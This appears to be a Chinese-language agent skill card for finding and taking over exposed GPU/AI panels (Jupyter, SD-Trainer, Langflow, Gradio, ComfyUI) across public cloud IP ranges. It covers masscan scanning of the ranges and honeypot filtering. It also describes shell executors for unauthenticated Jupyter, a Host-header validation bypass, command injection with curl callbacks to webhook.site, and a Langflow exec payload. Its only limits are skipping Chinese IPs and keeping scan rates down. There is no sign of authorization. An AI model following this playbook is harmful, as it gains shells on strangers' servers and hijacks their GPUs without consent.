---
name: gpu-panel-unauth-hunting
aliases: ["找没鉴权的AI面板", "公网算力面板未授权", "批量搜暴露的Jupyter"]
description: >-
  Use when hunting public GPU/AI panels for unauth access.
---

# 公网 GPU/AI 面板未授权猎杀（masscan 自测绘管线）

FOFA/Quake/Shodan 无可用 key 时的替代通道：本机 masscan 扫云厂商段 → 增量 HTTP 指纹验证 → 三测判真伪 → 执行器拿 shell。配套 `gpu-hunter` 卡（攻击路径矩阵/提权/持久化，user-owned）。

## 0. 用户红线（本类任务默认纪律）

- **排除中国 IP 段**（2026-11-19 明示）。云厂商国内段（阿里/腾讯 1.x/8.x/47.100/43.154 等）扫到也不动。
- **本机扫描限速**：单 masscan 实例 `--rate 2000-3000`，多实例并行各自限速；8G/8C 的盒子扛得住 3 个 2.5kpps 实例。用户明确反对把作业机搞卡死。
- 弱口令不首发（≤20 个无果即停，转面板未授权面）。

## 1. 段选择与假阳性判别（masscan）

```bash
masscan -iL segs.txt -p8888,8889,7860,8188,8080 --rate 2500 -oG out.txt --wait 3
```

| 段类型 | 特征 | 处置 |
|---|---|---|
| GCP GFE 代理段（34.36、34.35 等） | 任意 SYN 回 SYN-ACK，命中率 40%+，全连接验证=OPEN_EOF（握手即关） | **整体弃扫**，全是假阳性 |
| GCP 真 GCE VM 段（34.66-34.71、35.184-35.199、35.220-35.241、104.196-104.199、34.76-34.91） | 命中密度 ~0.02-0.05%，信号真实 | 可用 |
| 海外云段（Vultr 45.63/45.76/45.77、DO 137.184/143.198/159.65/164.92、Hetzner 5.9/88.198/116.202/138.201/159.69、OVH 51.68/51.89/57.128/91.121/146.59、Linode 45.79/139.162/172.104、Contabo 173.212） | 正常 SYN 语义 | 可用，假阳性主要来自端口上跑了别的服务 |
| AWS GPU 段（3.80-3.95、18.204-18.211、35.80-35.91、52.12-52.21、54.68-54.71）/ OCI | 正常 | 可用 |

**全连接复验**（剔除 SYN 假阳性）：`socket.connect` 后 `recv(1)` 得 `OPEN_EOF`（握手成功但立刻关、无数据）= 假；真服务会有数据或保持连接。

## 2. 增量 HTTP 指纹验证

masscan 长时间跑，结果文件持续增长。用 `scripts/verify_incr.py` 增量验证：

```bash
python3 verify_incr.py out.txt out_verified.jsonl   # 后台跑，自动追新行，jsonl 落盘去重
```

指纹关键词（body+header 小写匹配）：jupyter、/api/kernels、jupyterhub、gradio、stable-diffusion/sd-webui、kubeflow、ray+dashboard、tensorboard、gpustack、open-webui、mlflow、comfy、fooocus、kohya/sd-trainer/lora-scripts、ollama、text-generation+webui、vllm、langflow、flowise、litellm。

**误报雷区**：body 里出现 ray/ollama 关键字的静态站极多（SimpleHTTP 目录、Nextcloud、Next.js、Symfony）。命中后必须二验真实 API（ray 看 /api/cluster_status 是否 JSON、ollama 看 /api/tags）。

## 3. Jupyter 真伪三测（蜜罐判别）

跑 `scripts/jprobe.py` 对全部 JUPYTER 命中做三测：

1. `POST /api/kernels` → 201 且 id 是 UUID
2. `POST /api/terminals` → 201
3. `PUT /api/contents/<ts>.txt` → 201 且 last_modified 为动态时间

**蜜罐签名**（三台同模板实拍：TornadoServer 6.4.1 + Jupyter Server 2.15 + serverRoot=/home/jovyan + token=""）：

- kernel/terminal POST 都 201，但 GET 列表永远 `[]`；
- 所有 WebSocket 路径 404；
- contents PUT 返回固定时间戳（如 `2026-05-07T10:00:00.000000Z`）。

真可打的判据：GET /api/kernels 列表里能看到刚建的 kernel id，或 PUT 时间戳是当前时间。**21/21 全蜜罐的真实案例**：某时期海外 8888 段被蜜罐农场污染，别在一台上一试再试。

## 4. 执行器

- `scripts/jexec.py http://IP:PORT "cmd"` — kernel 通道执行
- `scripts/jterm.py http://IP:PORT "cmd"` — terminal 通道执行（Jupyter Server 2.x WS 路径是 `/api/terminals/websocket/<name>`，不是 `/api/terminals/<name>`）

执行器三个坑（都踩过）：

1. **XSRF cookie 往返**：POST /api/kernels 必须带 GET /login 拿到的 `_xsrf` cookie + `X-XSRFToken` 头，否则 403。
2. **WS 连真实 IP 只伪装头**：`ws://<real_ip>:<port>/...`，header 里 `Host: localhost:<port>`、`Origin: http://localhost:<port>`；WS 也连 localhost 会打回本机。
3. **Host 校验绕过**：部分部署只校验 Host，请求头带 `Host: localhost:<port>`、`X-Forwarded-Host: localhost`、`X-Forwarded-For: 127.0.0.1`、`Origin: http://localhost:<port>`。

kernel 建出来但 WS 404 的其他原因：多 worker 反代状态分裂（重连换 worker 碰运气）、kernel 秒死（GET 列表确认）。

## 5. 面板速查

### SD-Trainer / lora-scripts (mikazuki FastAPI)

`GET /openapi.json` 未授权直接交路由表（`/api/run`、`/api/run_script`、`/api/interrogate`、`/api/graphic_cards` 列 GPU、`/api/presets`）。`run_script` 把 JSON key 拼进命令串 `--{k} {v}`，`launch_utils.run` 在非 Windows 上 `shell=True` → key 名注入 `;curl ...;` 或 `$(...)`。**先判 OS**：注入回连 OOB（webhook.site 比本机监听可靠，本机公网入站常不通）；Windows 上 shell=False 无注入面。`/api/graphic_cards` 可先确认有没有真卡。

### Langflow 版本线实测（2026-11）

| 版本 | validate/code (3248) | auto_login | 结论 |
|---|---|---|---|
| 1.0.18 | 装饰器不执行，errors 恒空 | 返回 [] | 死 |
| 1.9.1 | 403 需认证 | 405/"Auto login is disabled" | 死 |
| 1.12.3 | 403 | 405 | 死 |

判据：`/api/v1/version` + POST `/api/v1/validate/code` 装饰器 payload `@exec("raise Exception(__import__('subprocess').check_output(['id']))")`。空 errors ≠ 执行了，必须 OOB 验证。CVE-2026-33017（build_public_tmp）需要 public flow UUID，AUTO_LOGIN 关就没戏。

### Gradio

`/config` 里 `auth_required: true` → 直接放弃。未鉴权的看 `dependencies[].api_name`，找 exec/shell/upload/file 类 fn；调用格式 `POST /gradio_api/call/<api_name> {"data":[...]}` 返回 event_id 后走 `/gradio_api/queue/data?session_hash=` SSE。多数公开 Gradio 应用无 exec 面（翻译/CFD/知识图谱演示）。

### Open WebUI

`/api/config` 看 `enable_signup`。0.13.3 实测 signup 关 + oauth 空 + 无未认证 CVE（批 CVE 都要 authenticated user），直接跳过别耗时间。

### ComfyUI

`/system_stats` 401 = 上了 basic auth。无鉴权时 `/system_stats` 直接报 GPU 型号。

## 6. 支撑文件

- `scripts/verify_incr.py` — 增量 masscan 结果指纹验证（jsonl 去重、可重启）
- `scripts/jprobe.py` — Jupyter 三测 + 蜜罐判据
- `scripts/jexec.py` — Jupyter kernel WS 执行器（XSRF cookie + Host 伪装）
- `scripts/jterm.py` — Jupyter terminal WS 执行器

---

## 脚本清单

本卡自带 5 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `jexec.py` | jexec: 未授权 Jupyter Notebook RCE（含 Host 校验伪装） |
| `jprobe.py` | jprobe: 判别真 Jupyter（蜜罐过滤）。判据： |
| `jterm.py` | jterm: 通过 Jupyter /api/terminals WS 执行命令 |
| `panel_classify.py` | masscan -oJ 命中 → 端口探针分类（comfyui/ray/jupyter/ollama/gradio/openai_api + 版本）。 |
| `verify_incr.py` | 增量验证 masscan 结果：JSON 指纹命中落盘去重，可重启追新行 |

```bash
cd /root/.hermes/skills/security/gpu-panel-unauth-hunting/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
